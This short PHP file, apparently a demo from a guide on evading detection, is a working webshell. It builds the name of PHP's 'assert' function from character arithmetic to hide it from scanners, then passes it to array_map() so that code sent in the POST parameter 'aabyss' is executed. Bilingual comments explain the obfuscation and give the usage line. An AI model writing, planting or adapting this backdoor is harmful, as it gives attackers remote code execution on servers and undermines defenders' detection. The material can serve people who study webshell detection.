<?php
// Demo for Guide 4.2 array_map() | 手册 4.2 回调函数绕过
// ASCII编码解密后为 assert 高危函数
// 用法 Usage: POST aabyss=<php_code>
function fun() {
	$f =  chr(98-1).chr(116-1).chr(116-1).chr(103-2).chr(112+2).chr(110+6);
	return ''.$f;
}
$user = fun();    // 拿到 assert 高危函数
$pass =array($_POST['aabyss']);
array_map($user,$user = $pass );
